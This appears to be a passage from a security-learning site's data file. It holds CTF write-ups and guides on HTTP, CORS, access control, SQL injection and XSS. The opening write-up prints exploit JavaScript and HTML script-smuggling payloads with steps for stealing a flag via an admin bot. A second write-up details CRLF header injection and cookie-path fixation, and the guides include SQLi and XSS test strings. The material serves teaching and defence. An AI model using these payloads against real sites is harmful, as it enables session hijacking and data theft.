URLSearchParams(location.search).get('k')||1);if(k>6)return;navigation.addEventListener('navigate',e=>{if(e.navigationType!='traverse')return;const m=/shift=([a-f0-9]+)/.exec(e.destination.url);if(m){p('shift '+m[1],1);location.replace(location.pathname+'?s='+m[1])}else location.replace(location.pathname+'?k='+(k+1))});history.go(-k)})()\n~~~\n\n{{history.go(-k)}} starts with {{k = 1}} and retries one entry further back\neach time, since the shift-redirect entry isn't at a fixed depth (the bot's\nown pre-load navigations are {{replace}} navigations, shifting the history\nstack).\n\n### Reproduction\n\n1. Register an account, grab your {{psid}} cookie value from devtools.\n2. Create note **A** with any placeholder content; note its id.\n3. Create note **B** with:\n\n   ~~~html\n   <select><xmp><option title=\"</xmp></select><meta http-equiv='refresh' content='0;url=/notes/<A>/print'>\"></select>\n   ~~~\n\n   substituting {{<A>}}'s real id.\n4. Edit note **A** to the combined payload (the JS above embedded via the\n   {{<select>}}/adoption-agency script-smuggling markup), with {{__PSID__}}\n   set to your cookie, {{__B__}} set to B's id, and {{__S0__}} left empty:\n\n   ~~~html\n   <select><xmp><!--</xmp></select><select><button><selectedcontent><b><option>Z</option><div><script>JS</script></b></selectedcontent></button></select>--></select>\n   ~~~\n\n5. On A, click \"Send to archive desk.\"\n6. ~20 s later, reload A — the archivist's bot leaves a comment with the\n   leaked shift code.\n7. Edit A again, same payload but with {{__S0__}} set to that code.\n8. After the 30 s cooldown, send again.\n9. Reload A ~20 s later.\n\n## Flag / proof\n\nBoth bot comments appear on note A: the shift-code comment from the first\nround, and the escrow response from the second — containing {{nite{...}}}.\n\n## Lessons learned\n\n- Any HTML sanitizer built on a parser other than the exact one that will\n  later render the content is a parser-differential bug waiting to be\n  found — \"customizable select\" alone was enough to desynchronize parse5\n  from Chrome 160's real tokenizer behavior.\n- A sanitizer walker that only visits elements and skips comment nodes\n  entirely gives an attacker a free hiding place for payloads that a\n  different parser will not treat as comments at all.\n- {{strict-dynamic}}'s \"not parser-inserted\" carve-out assumes that flag is a\n  reliable proxy for \"the page author wrote this script, not an injected\n  one\" — but the flag is mutable mid-parse, and the adoption agency\n  algorithm (an ordinary, spec-compliant parsing recovery mechanism) can\n  detach and reattach a script element in a way that clears it entirely.\n- Cookie {{Path}} scoping from a subdomain can fixate a victim's session for\n  one narrow path without ever learning their real session identifier —\n  worth auditing any app that sets broad {{Domain}} cookies alongside\n  path-sensitive routes.\n- The Navigation API's {{navigate}} event can leak a destination URL during a\n  {{traverse}} navigation even when {{Referrer-Policy}} and nulled history-entry\n  URLs are both in place — treat in-page back/forward navigation as a\n  potential information leak channel, not just an inert UX feature.\n- When a required secret is only available in a narrow, shared time window\n  (here, an hourly shift code), splitting an exploit into independent\n  rounds that each persist their findings (via an attacker-controlled\n  comment, in this case) is a practical way around strict per-run time\n  budgets.\n\n## References\n\n- W3C CSP3 spec section on {{strict-dynamic}} and parser-inserted scripts.\n- WHATWG HTML Standard, adoption agency algorithm.\n- Chromium source: {{third_party/blink/renderer/core/frame/csp/csp_directive_list.cc}},\n  {{third_party/blink/renderer/core/script/script_loader.cc}},\n  {{third_party/blink/renderer/core/html/forms/html_selected_content_element.cc}},\n  {{third_party/blink/renderer/core/html/parser/html_construction_site.cc}}."
  },
  {
    "id": "think-outside-the-box",
    "title": "Think Outside The Box",
    "cat": "web",
    "sub": "Access Control",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-17",
    "tags": [
      "jwt",
      "cookie-injection",
      "crlf",
      "access-control",
      "admin-bot",
      "ctf"
    ],
    "desc": "A web challenge where CRLF injection in a CSP reporting endpoint enables path-scoped JWT cookies, causing an admin integrity-check workflow to write the flag into the attacker's own box.",
    "event": "niteCTF 2026",
    "credit": "miauzxw",
    "creditUrl": "https://github.com/miauzxw/nitectf-2026/blob/main/boxes.md",
    "objectives": [
      "Understand how cookie paths affect which cookies are sent with a request",
      "Identify trust-boundary mistakes across multi-request admin workflows",
      "Recognize response-header injection through unsafe CRLF handling",
      "Trace how an admin bot can be abused through an HTML injection sink"
    ],
    "prereqs": [
      "Basic familiarity with HTTP cookies, JWTs, and browser request behavior",
      "Basic knowledge of HTML injection and web application access control",
      "Familiarity with reading Node.js / Express source code"
    ],
    "refs": [
      {
        "t": "OWASP Broken Access Control",
        "u": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/",
        "k": "External reference"
      },
      {
        "t": "OWASP HTTP Response Header Injection",
        "u": "https://owasp.org/www-community/attacks/HTTP_Response_Splitting",
        "k": "External reference"
      }
    ],
    "body": "## Challenge summary\n\nThe flag is stored in box {{3}}, owned by the administrator, with {{isSet}} already set to {{true}} at application startup:\n\n~~~javascript\ndb.boxes.push({\n  boxId: 3,\n  userId: adminId,\n  isSet: true,\n  boxValue: FLAG_VALUE\n});\n~~~\n\nAn administrator session alone is not enough to read the flag. Every box route checks that the box belongs to the currently authenticated user:\n\n~~~javascript\nentry.userId === req.user.id\n~~~\n\nThe {{/readBoxData}} endpoint also requires the password of the currently logged-in account. Since box {{3}} belongs to the admin, reading it directly would require the administrator's password.\n\nThe goal is therefore not to read the administrator's box directly. Instead, the idea is to make the administrator's integrity-check workflow copy the flag into a box owned by the attacker.\n\n## Initial analysis\n\nAuthentication uses a JWT stored in an {{httpOnly}}, {{SameSite=Lax}} cookie named {{jwt}}.\n\nThe login endpoint sets the cookie on the default path {{/}}. The {{authenticate()}} middleware reads the token, extracts the user ID, and reloads that user from the database.\n\nThe important detail is that the browser can store more than one cookie with the same name when their paths differ. A request may therefore carry multiple {{jwt}} cookies, and the cookie with the more specific path is sent first.\n\nThe application uses {{cookie-parser}} (version {{0.7.2}}), which keeps the first cookie value it encounters for a duplicated cookie name. This makes cookie ordering important.\n\n## Finding the useful admin workflow\n\nThe first interesting endpoint is {{/boxDefaults}}:\n\n~~~javascript\napp.get('/boxDefaults', authenticate, (req, res) => {\n  if (!req.user.isAdmin) {\n    return res.status(403).send(\n      'This action requires an administrator'\n    );\n  }\n\n  return res.status(200).json({\n    defaults: [\n      { boxId: 0, boxValue: 'box-0 default content' },\n      { boxId: 1, boxValue: 'box-1 default content' },\n      { boxId: 2, boxValue: 'box-2 default content' },\n      { boxId: 3, boxValue: FLAG_VALUE },\n    ],\n  });\n});\n~~~\n\nThis endpoint returns the flag in clear text, but only to an administrator.\n\nThe endpoint is used by the integrity-check button in {{boxes.html}}. The relevant workflow is:\n\n1. Call {{/user}} and check whether the current user is an administrator.\n2. Call {{/getBoxData}} to retrieve the current user's boxes.\n3. Find boxes whose {{isSet}} property is {{false}}.\n4. Call {{/boxDefaults}} to retrieve the default values.\n5. Call {{/storeBox}} for each missing box.\n\nThe important design mistake is that the administrator check happens only at the beginning. The browser makes several separate requests, and each request independently sends cookies according to its path.\n\nThe workflow does not ensure that all requests are authenticated as the same user.\n\n## The cookie-path idea\n\nThe browser can hold two cookies named {{jwt}} with different paths:\n\n- An administrator JWT on {{Path=/}}\n- The attacker's JWT on a more specific path, such as {{/getBoxData}}\n\nFor a request to {{/getBoxData}}, both cookies may match, but the more specific path is ordered first. With the duplicate-cookie behavior described above, the application can authenticate the request as the attacker.\n\nFor {{/user}} and {{/boxDefaults}}, the attacker cookies scoped to {{/getBoxData}} and {{/storeBox}} do not match. Those requests use the administrator cookie instead.\n\nThis creates the desired split:\n\n| Endpoint | Cookie used | Identity |\n|---|---|---|\n| {{/user}} | {{jwt}} on {{/}} | Admin |\n| {{/boxDefaults}} | {{jwt}} on {{/}} | Admin |\n| {{/getBoxData}} | {{jwt}} on {{/getBoxData}} | Attacker |\n| {{/storeBox}} | {{jwt}} on {{/storeBox}} | Attacker |\n\nAs a result, the integrity check passes its administrator check and retrieves the flag-bearing defaults, while the box lookup and writes operate on the attacker's account.\n\nThe remaining problem is getting the browser to store the path-scoped cookies.\n\n## Finding the injection point\n\nThe login page contains an HTML injection sink in its {{redirect}} parameter:\n\n~~~javascript\nconst dest =\n  new URLSearchParams(location.search).get('redirect') ||\n  '/boxes.html';\n\nconst note = document.createElement('p');\nnote.innerHTML = `Logged in. <a href=\"${dest}\">Continue</a>`;\n~~~\n\nThe redirect value is inserted into {{innerHTML}} without being safely encoded for an HTML attribute.\n\nThe page's Content Security Policy blocks inline script execution, but JavaScript execution is not necessary for this challenge. HTML elements that trigger same-origin requests are enough.\n\nThe challenge also has a {{/sendAdminURL}} feature that asks an admin bot to visit a same-origin URL. The bot implementation is not included in the provided source archive.\n\n## CRLF injection in the CSP reporting endpoint\n\nThe CSP header includes a reporting endpoint:\n\n~~~text\nreport-uri /csp-report\n~~~\n\nThe {{/csp-report}} route is absent from the partial source, but it is available on the challenge server.\n\nTesting the endpoint shows that it returns a {{204 No Content}} response and reflects the decoded request URL in a response header named {{X-Reported-Value}}.\n\nThe key issue is that URL decoding happens before the value is written into the response header. Encoded carriage-return and line-feed characters can therefore become actual header separators.\n\nA harmless probe demonstrates the behavior:\n\n~~~text\n/csp-report?q%0d%0aX-Probe:%20miau1\n~~~\n\nThe response includes an additional {{X-Probe}} header. This confirms that attacker-controlled input can inject a new response header.\n\nThe same behavior can be used to inject {{Set-Cookie}} response headers with chosen cookie paths. The browser then stores the resulting cookies for the challenge origin.\n\n## Chaining the issues\n\nThe exploit chain combines three weaknesses:\n\n1. HTML injection through the login page's {{redirect}} parameter.\n2. CRLF-based response-header injection through {{/csp-report}}.\n3. Inconsistent identity handling across the multi-request integrity-check workflow.\n\nThe injected HTML causes the admin bot's browser to make a same-origin request to {{/csp-report}}. The crafted request causes the response to set attacker-controlled {{jwt}} cookies scoped to {{/getBoxData}} and {{/storeBox}}.\n\nAfter the browser reaches {{/boxes.html}}, the integrity-check workflow makes its requests. The administrator cookie is used for the initial identity check and for {{/boxDefaults}}, while the path-specific attacker cookies are used for {{/getBoxData}} and {{/storeBox}}.\n\nThe workflow consequently sees the attacker's empty boxes, obtains the administrator-only defaults, and stores those defaults in the attacker's boxes.\n\n## Exploitation flow\n\nAt a high level, the sequence is:\n\n1. Register an account and log in as the attacker.\n2. Obtain the attacker's JWT. In this challenge, the login response also returns the token in its JSON body.\n3. Construct a login URL whose {{redirect}} value injects an HTML element that requests {{/csp-report}}.\n4. Use the CRLF behavior in {{/csp-report}} to set the attacker's JWT on the paths used by {{/getBoxData}} and {{/storeBox}}.\n5. Submit the URL through the challenge's admin-report feature.\n6. The admin bot visits the URL, logs in as the administrator, and stores the path-scoped cookies in its browser.\n7. The browser reaches {{/boxes.html}} and runs the integrity check.\n8. The integrity check reads the attacker's boxes, fetches the defaults as the administrator, and writes the defaults into the attacker's boxes.\n9. Read box {{3}} using the attacker's own account password.\n\nThe challenge's injected page also uses a meta refresh to navigate to {{/boxes.html}} after a short delay, so the browser reaches the integrity-check interface after processing the injected request.\n\n## Result\n\nAfter the admin bot completes the integrity check, the attacker's boxes are all marked as set:\n\n~~~json\n{\n  \"boxes\": [\n    { \"boxId\": 0, \"isSet\": true },\n    { \"boxId\": 1, \"isSet\": true },\n    { \"boxId\": 2, \"isSet\": true },\n    { \"boxId\": 3, \"isSet\": true }\n  ]\n}\n~~~\n\nBox {{3}} now belongs to the attacker and contains the value copied from the administrator's defaults. It can be read using the attacker's own password, revealing the flag.\n\n## Root cause\n\nThe challenge is caused by multiple trust-boundary failures working together:\n\n- **Unsafe HTML construction:** The {{redirect}} parameter is inserted into {{innerHTML}} without context-aware escaping.\n- **CRLF response-header injection:** The CSP reporting endpoint decodes attacker-controlled input and places it into a response header without rejecting CR/LF characters.\n- **Duplicate-cookie ambiguity:** Authentication relies on a cookie name that can appear more than once with different paths.\n- **Inconsistent authentication across requests:** The integrity-check workflow checks administrator status once, then performs later operations without ensuring that the same identity is used throughout.\n- **Sensitive data exposure:** {{/boxDefaults}} returns the flag in clear text to any request authenticated as an administrator.\n\n## Lessons learned\n\n- Escape untrusted values before inserting them into HTML. Prefer safe DOM APIs such as assigning {{textContent}} or setting validated attributes.\n- Reject carriage-return and line-feed characters in any value that may reach an HTTP response header.\n- Avoid relying on ambiguous duplicate cookie names. Use a single, consistently scoped authentication cookie and reject ambiguous authentication input.\n- Enforce authorization independently on every server-side operation.\n- Do not let a client-side workflow carry an authorization decision from one request into later requests.\n- Keep secrets out of general-purpose configuration or defaults endpoints. Return only the data required by the current operation.\n- Treat admin-bot URL features as security-sensitive entry points and validate destinations carefully.\n\n## References\n\n- OWASP Broken Access Control: https://owasp.org/Top10/A01_2021-Broken_Access_Control/\n- OWASP HTTP Response Splitting: https://owasp.org/www-community/attacks/HTTP_Response_Splitting"
  },
  {
  id: "http-fundamentals",
  title: "HTTP Fundamentals for Security Testing",
  cat: "web", sub: "Web Fundamentals", diff: "Beginner", type: "Guide", origin: "Original",
  date: "2026-12-18", featured: true,
  tags: ["http", "headers", "methods", "cookies", "https"],
  desc: "How HTTP requests, responses, headers, methods and status codes work, and which parts matter when you test web applications.",
  objectives: ["Read a raw HTTP request and response", "Explain what HTTPS does and does not protect", "Identify client-controlled inputs in a request"],
  prereqs: ["Basic comfort with a browser and a terminal"],
  refs: [
    { t: "MDN — HTTP overview", u: "https://developer.mozilla.org/en-US/docs/Web/HTTP", k: "Official documentation" },
    { t: "RFC 9110 — HTTP Semantics", u: "https://www.rfc-editor.org/rfc/rfc9110", k: "Standard" }
  ],
  related: ["cs-http-status", "sop-cors"],
  body: md`
## Detailed explanation
HTTP is an application-layer request/response protocol. A client (usually a browser) sends a request and a server returns a response. HTTP itself is **stateless**: every exchange is independent. Anything that feels like a "session" is built on top using cookies, tokens or other headers. HTTPS is HTTP carried inside TLS, which adds confidentiality, integrity and server authentication for the connection. It says nothing about whether the application behind it is secure.

## How it works
A request consists of a method, a target, headers and an optional body:

~~~http
POST /api/login HTTP/1.1
Host: app.example
Content-Type: application/json
Content-Length: 43

{"user":"alice","password":"correct-horse"}
~~~

And the response:

~~~http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: sid=abc123; HttpOnly; Secure; SameSite=Lax

{"ok":true}
~~~

- **Methods** express intent: {{GET}} read, {{POST}} create or act, {{PUT}}/{{PATCH}} modify, {{DELETE}} remove. "Safe" methods such as GET *should not* change state, but nothing forces a server to obey that.
- **Status codes** are grouped by class: 1xx informational, 2xx success, 3xx redirection, 4xx client error, 5xx server error. See [[cs-http-status]].
- **Headers** carry metadata: content type, caching, cookies, authentication, CORS policy and browser security policies.

## Common misconceptions
- "HTTPS means the site is safe." It protects the transport only. SQL injection works fine over TLS.
- "Hidden form fields and client-side checks enforce rules." The client is attacker-controlled. Only server-side checks count.
- "POST is more secure than GET." Both are fully visible to whoever controls the client. GET merely leaks into logs and browser history more easily.
- "403 and 404 are always truthful." Servers sometimes return 404 to hide that a resource exists. Differences between the two can leak information.

## Detection methodology
When assessing an application you are authorized to test, first map what the client controls: path segments, query parameters, body fields, headers and cookies. Reproduce an action in the browser DevTools Network tab, then replay it with a proxy or {{curl}} so you can change one thing at a time.

~~~bash
curl -i -v https://app.example/ -H 'Accept: application/json'
~~~

Compare responses with and without the session cookie, and with different methods on the same path.

## Defensive considerations
Enforce HTTPS and HSTS. Set {{HttpOnly}}, {{Secure}} and {{SameSite}} on cookies. Send an explicit {{Content-Type}} with {{X-Content-Type-Options: nosniff}}. Keep sensitive values out of URLs. Validate every input on the server.

## Authorized lab suggestions
Run OWASP Juice Shop locally and watch its traffic in DevTools, then in Burp Suite Community. Work through the PortSwigger Web Security Academy introductory material.

## Common mistakes
- Only testing through the browser UI and never replaying requests
- Ignoring response headers
- Assuming a parameter is safe because the UI never lets you change it
`
},
{
  id: "sop-cors",
  title: "Same-Origin Policy and CORS",
  cat: "web", sub: "Web Fundamentals", diff: "Intermediate", type: "Guide", origin: "Original",
  date: "2026-12-18",
  tags: ["sop", "cors", "origin", "browser", "preflight"],
  desc: "What the browser actually enforces across origins, how CORS relaxes it, and the classic misconfigurations.",
  objectives: ["Define an origin", "Explain why CORS is not an authentication mechanism", "Recognize dangerous Access-Control-Allow-* combinations"],
  prereqs: ["[[http-fundamentals]]", "Basic JavaScript (fetch)"],
  refs: [
    { t: "MDN — Same-origin policy", u: "https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy", k: "Official documentation" },
    { t: "MDN — CORS", u: "https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS", k: "Official documentation" },
    { t: "Fetch Standard (CORS protocol)", u: "https://fetch.spec.whatwg.org/", k: "Standard" }
  ],
  related: ["http-fundamentals", "access-control-family"],
  body: md`
## Detailed explanation
An **origin** is the tuple *scheme + host + port*. {{https://app.example}} and {{https://app.example:8443}} are different origins, as are {{http://app.example}} and {{https://app.example}}. The **Same-Origin Policy (SOP)** is a browser rule that stops a page from one origin *reading* responses from another. **CORS** (Cross-Origin Resource Sharing) is the opt-in mechanism by which a server tells the browser "this other origin may read my responses".

## How it works
SOP restricts **reading**, not **sending**. A page can still cause the browser to send a cross-origin request (a form post, an image load); it just cannot read the response unless the server permits it. That is why CORS does not protect against CSRF.

For "non-simple" requests (custom headers, JSON content type, methods like PUT), the browser first sends a **preflight**:

~~~http
OPTIONS /api/data HTTP/1.1
Origin: https://site-a.example
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type

HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://site-a.example
Access-Control-Allow-Methods: PUT
Access-Control-Allow-Headers: content-type
Access-Control-Allow-Credentials: true
~~~

Only if the answer allows the request does the browser send the real one. With {{Access-Control-Allow-Credentials: true}}, the browser attaches cookies, and the allowed origin must be a **specific** origin: browsers reject the wildcard {{*}} together with credentials.

## Common misconceptions
- "CORS blocks attackers." It restricts *browsers*. {{curl}} ignores it completely.
- "CORS protects against CSRF." Simple requests are sent regardless; use SameSite cookies and CSRF tokens.
- "Allowing {{null}} is harmless." Sandboxed iframes and some local contexts send {{Origin: null}}, so allowing it effectively allows anyone.

## Detection methodology
In an authorized test, send requests with different {{Origin}} values and compare the {{Access-Control-Allow-Origin}} and {{Access-Control-Allow-Credentials}} headers:

~~~bash
curl -s -I https://api.app.example/me -H 'Origin: https://untrusted.example' -H 'Cookie: sid=YOUR_TEST_SESSION'
~~~

Red flags: the server **reflects** any origin; reflects it together with credentials; trusts {{null}}; uses a sloppy suffix or regex match ({{app.example.untrusted.example}}); trusts every subdomain while one subdomain is vulnerable to XSS. Impact depends on whether the endpoint returns sensitive data for an authenticated user.

## Defensive considerations
Use an explicit allowlist of exact origins. Never reflect the Origin header blindly. Avoid credentials unless required. Add {{Vary: Origin}} when the response depends on it. Keep authorization server-side: CORS is a browser policy, not access control.

## Authorized lab suggestions
PortSwigger Academy has CORS labs. Build two tiny local servers on different ports and observe SOP and preflights in DevTools.

## Common mistakes
Testing with curl and concluding "no CORS issue" (or the reverse); forgetting that the preflight and the actual response can differ; reporting a reflected origin on an endpoint that returns no sensitive data.
`
},
{
  id: "access-control-family",
  title: "Broken Access Control, IDOR, BOLA and BFLA — What Is the Difference?",
  cat: "web", sub: "Access Control", diff: "Intermediate", type: "Guide", origin: "Original",
  date: "2026-12-18", featured: true,
  tags: ["idor", "bola", "bfla", "authorization", "privilege-escalation", "access-control"],
  desc: "Four terms that are constantly mixed up, defined precisely, with root causes, a test method and fixes.",
  objectives: ["Distinguish IDOR, BOLA, BFLA and broken access control", "Test object- and function-level authorization with two accounts", "Describe a robust server-side fix"],
  prereqs: ["[[http-fundamentals]]", "Understanding of login sessions"],
  refs: [
    { t: "PortSwigger — Access control vulnerabilities", u: "https://portswigger.net/web-security/access-control", k: "Learning platform" },
    { t: "PortSwigger — IDOR", u: "https://portswigger.net/web-security/access-control/idor", k: "Learning platform" },
    { t: "OWASP IDOR Prevention Cheat Sheet", u: "https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html", k: "Official documentation" },
    { t: "OWASP API Security Project", u: "https://owasp.org/API-Security/", k: "Official documentation" },
    { t: "OWASP Top 10", u: "https://owasp.org/www-project-top-ten/", k: "Official documentation" }
  ],
  related: ["sop-cors", "http-fundamentals"],
  body: md`
## Detailed explanation
Access control answers: *who may perform which action on which object?* Authentication proves identity; authorization decides permissions. Four related terms:

- **Broken access control** is the umbrella category: any failure to enforce the intended authorization policy. It was ranked first in the OWASP Top 10 2021.
- **IDOR** (insecure direct object reference) is a *cause*: the application takes an object identifier from the client, such as {{/invoices/1042}}, and uses it without checking that the current user may access that object.
- **BOLA** (broken object-level authorization) is the API-world name for the same object-level failure and holds first place in the OWASP API Security Top 10 (2019 and 2023 editions). In practice IDOR and BOLA overlap heavily. BOLA stresses that the remedy is an authorization check on every object access, not "hiding" identifiers.
- **BFLA** (broken function-level authorization) means a user can call a *function* they should not, such as a regular user invoking {{POST /api/admin/users}}. The object may be irrelevant; the action itself is the problem.

**Horizontal** escalation: same privilege level, other users' data. **Vertical** escalation: gaining a higher privilege level.

## How it works
Typical root cause: the server authenticates the caller but never authorizes the object.

~~~python
# Vulnerable: knows WHO you are, never checks WHAT you may read
@app.get("/api/invoices/<int:invoice_id>")
def get_invoice(invoice_id):
    return db.invoices.get(id=invoice_id)

# Fixed: ownership is part of the lookup; deny by default
@app.get("/api/invoices/<int:invoice_id>")
def get_invoice(invoice_id):
    inv = db.invoices.get(id=invoice_id, owner_id=current_user.id)
    if inv is None:
        abort(404)
    return inv
~~~

Related flaws: **forced browsing** (reaching an unlinked admin URL), **mass assignment** (client sets fields like {{role}} that the server binds blindly), **parameter tampering**, and **multi-tenant isolation** failures where one tenant's identifier reaches another tenant's data.

## Common misconceptions
- "Random UUIDs fix IDOR." They make guessing harder, but leaked or shared identifiers still work. Authorization is the fix.
- "Being logged in means being allowed." Authentication is not authorization.
- "Hiding the admin button secures the function." That is client-side presentation, not enforcement.
- "Only the URL path matters." Identifiers also travel in bodies, headers, GraphQL arguments and WebSocket messages.

## Detection methodology
In an authorized environment, create **two accounts you own** (A and B). Perform an action as A and record every request containing an identifier. Replay it with B's session and compare status, body and side effects. Repeat for each HTTP method, since GET may be protected while PUT or DELETE is not. For function-level checks, replay privileged requests (captured from an admin test account) using a low-privilege session. Record exactly what was exposed or changed, because impact drives severity.

## Defensive considerations
Centralize authorization in one layer and **deny by default**. Scope every query by owner or tenant. Bind only an allowlist of fields from client input. Write automated tests that use two users and assert 403/404. Log authorization failures and alert on enumeration patterns.

## Authorized lab suggestions
PortSwigger Academy access-control labs, OWASP Juice Shop, and OWASP crAPI (an intentionally vulnerable API) for BOLA/BFLA practice.

## Common mistakes
- Testing only GET
- Treating a 403 on one method as proof the object is protected
- Demonstrating a flaw using real users' data instead of your own accounts
- Reporting "sequential IDs" without showing unauthorized access
`
},
{
  id: "sql-injection",
  title: "SQL Injection: Mechanics, Variants and Prevention",
  cat: "web", sub: "Injection", diff: "Beginner", type: "Guide", origin: "Original",
  date: "2026-12-18", featured: true,
  tags: ["sqli", "injection", "blind", "union", "parameterized-queries"],
  desc: "Why SQL injection happens, how in-band, blind and out-of-band variants differ, and why parameterized queries are the real fix.",
  objectives: ["Explain the root cause (code/data mixing)", "Name the main SQLi variants and how each leaks data", "Apply parameterized queries correctly"],
  prereqs: ["Basic SQL (SELECT, WHERE)", "[[http-fundamentals]]"],
  refs: [
    { t: "PortSwigger — SQL injection", u: "https://portswigger.net/web-security/sql-injection", k: "Learning platform" },
    { t: "OWASP SQL Injection Prevention Cheat Sheet", u: "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html", k: "Official documentation" }
  ],
  related: ["http-fundamentals", "access-control-family"],
  body: md`
## Detailed explanation
SQL injection (SQLi) happens when untrusted input is concatenated into a SQL statement so it changes the **structure** of the query rather than being treated as data. The root cause is mixing code and data in one string.

## How it works
~~~python
# Vulnerable: string concatenation
q = "SELECT * FROM users WHERE name = '" + name + "' AND pass_hash = '" + h + "'"
~~~

If {{name}} is {{admin'--}}, the query becomes {{SELECT * FROM users WHERE name = 'admin'--' AND ...}}. The quote closes the string and {{--}} comments out the password check. The database cannot tell which part the developer wrote.

Variants differ in how data comes back:

- **Error-based**: the database error message contains data or reveals structure.
- **UNION-based**: appended {{UNION SELECT}} returns extra rows in the normal response. The injected query must match the original column count and compatible types.
- **Blind (boolean)**: no data is shown, but the page behaves differently when a condition is true or false.
- **Blind (time-based)**: a conditional delay reveals the answer.
- **Out-of-band**: the database is made to contact an external system.

The fix, **parameterized queries**, sends the SQL structure and the values separately:

~~~python
cur.execute("SELECT * FROM users WHERE name = %s AND pass_hash = %s", (name, h))
~~~

(The placeholder style, {{%s}}, {{?}} or {{:name}}, depends on the driver.)

## Common misconceptions
- "Escaping quotes is enough." Escaping is fragile and context-dependent; numeric contexts need no quotes at all.
- "A WAF fixes it." A WAF reduces noise. It is not a fix.
- "Only login forms are affected." Any parameter reaching a query counts: search, sort order, headers, cookies, JSON fields.
- "ORMs make SQLi impossible." Raw query escapes and dynamically built {{ORDER BY}} or column names are still injectable.

## Detection methodology
In a lab or authorized target, change **one parameter at a time** and watch for: database error messages, differences in response between logically true and false conditions, and timing differences. Determine the context first (string, number, identifier). Prefer manual, low-impact probing. If you use automated tools, configure them conservatively and only against systems you are authorized to test, because they can generate heavy load and modify data.

## Defensive considerations
1. Parameterized queries or prepared statements everywhere.
2. For identifiers ({{ORDER BY}} column, table names) use a server-side **allowlist**.
3. Run the application with a least-privilege database account.
4. Return generic errors to users and log details server-side.
5. Treat input validation as defence in depth, not the primary control.

## Authorized lab suggestions
PortSwigger SQL injection labs, OWASP Juice Shop, DVWA and WebGoat, all intentionally vulnerable and meant to be attacked locally or in the vendor's lab environment.

## Common mistakes
- Testing production systems
- Using destructive statements ({{DROP}}, {{UPDATE}}) as "proof"
- Confusing an application error with a database error
- Stopping at "it errors" without establishing real impact
`
},
{
  id: "xss-output-encoding",
  title: "Cross-Site Scripting and Contextual Output Encoding",
  cat: "web", sub: "Cross-Site Scripting", diff: "Intermediate", type: "Guide", origin: "Original",
  date: "2026-12-18", featured: true,
  tags: ["xss", "dom", "csp", "encoding", "sinks", "reflected", "stored"],
  desc: "Reflected, stored and DOM-based XSS, why the output context decides the defence, and what CSP can and cannot do.",
  objectives: ["Classify reflected, stored and DOM XSS", "Pick the right encoding for each output context", "Identify dangerous DOM sinks and safe alternatives"],
  prereqs: ["HTML and basic JavaScript", "[[sop-cors]]"],
  refs: [
    { t: "PortSwigger — Cross-site scripting", u: "https://portswigger.net/web-security/cross-site-scripting", k: "Learning platform" },
    { t: "OWASP XSS Prevention Cheat Sheet", u: "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html", k: "Official documentation" },
    { t: "MDN — Content Security Policy", u: "https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP", k: "Official documentation" }
  ],
  related: ["sop-cors", "http-fundamentals"],
  body: md`
## Detailed explanation
XSS occurs when attacker-controlled data is interpreted as active content (HTML or JavaScript) in a victim's browser, running with the **origin and privileges of the vulnerable site**. Because script runs in that origin, SOP does not stop it: it can read page data and act as the user.

- **Reflected**: the payload arrives in the request and is echoed in the immediate response.
- **Stored**: the payload is saved (comment, profile) and served to other users later.
- **DOM-based**: client-side JavaScript reads a *source* ({{location.search}}, {{location.hash}}, {{postMessage}}) and writes it to a dangerous *sink*. The server may never see the payload.

## How it works
The browser's parser changes state depending on where data lands, so the correct defence depends on the **context**:

- **HTML body**: encode {{<}} {{>}} {{&}} (and quotes) as entities.
- **Attribute value**: always quote the attribute and encode quotes; never let data become an unquoted attribute or an event handler.
- **JavaScript context**: avoid placing data inside script. If you must, pass it as JSON data in a safe container and read it with {{JSON.parse}}.
- **URL context**: validate the scheme (allow {{https:}}, reject {{javascript:}}), then encode.

DOM sinks to treat as dangerous: {{innerHTML}}, {{outerHTML}}, {{insertAdjacentHTML}}, {{document.write}}, {{eval}}, {{setTimeout}} with a string, and assignments to {{location}}.

~~~js
// Vulnerable (DOM-based)
el.innerHTML = new URLSearchParams(location.search).get("name");

// Safe: treated as text, never parsed as HTML
el.textContent = new URLSearchParams(location.search).get("name");
~~~

## Common misconceptions
- "Input filtering stops XSS." Blocklists are routinely bypassed. Encode on **output**, for the specific context.
- "HttpOnly prevents XSS." It only stops script from reading that cookie. An attacker can still perform actions as the user.
- "CSP removes the need to fix XSS." CSP is defence in depth.
- "A popup is the impact." A popup proves script execution; real impact is what script could do in that origin.

## Detection methodology
In an authorized lab, submit a **unique harmless marker** (for example {{ssprobe7391}}) and search the response and the live DOM for it. Identify the context where it lands (inspect the element, not just view-source). Then check whether the characters that matter for that context ({{<}}, {{"}}, {{'}}) are encoded. For DOM XSS, trace sources to sinks in DevTools and review client-side code. A lab-only confirmation payload is {{<img src=x onerror=alert(document.domain)>}} in an HTML-body context; showing the domain proves *which origin* executes.

## Defensive considerations
Use a templating engine with **auto-escaping on by default** and avoid raw-output escape hatches. Prefer {{textContent}} over {{innerHTML}}. If you must render user HTML, sanitize with a maintained sanitizer (such as DOMPurify). Deploy a strict CSP, for example a nonce-based {{script-src}} plus {{object-src 'none'}} and {{base-uri 'none'}}. Set cookies {{HttpOnly}} and {{SameSite}}.

## Authorized lab suggestions
PortSwigger XSS labs (reflected, stored, DOM and context-specific), OWASP Juice Shop, DVWA.

## Common mistakes
- Encoding once for the wrong context
- Testing only {{<script>}} and missing attribute or JS contexts
- Calling a self-XSS (only affects yourself) a high-impact finding
- Forgetting that frameworks have unsafe escape hatches ({{dangerouslySetInnerHTML}}, {{v-html}})
`
},
{
  id: "bounty-read-scope",
  title: "How to Read a Bug Bounty Scope",
  cat: "bounty", sub: "Scope & Rules", diff: "Beginner", type: "Guide", origin: "Original",
  date: "2026-12-18", featured: true,
  tags: ["scope", "rules-of-engagement", "safe-harbor", "program-selection"],
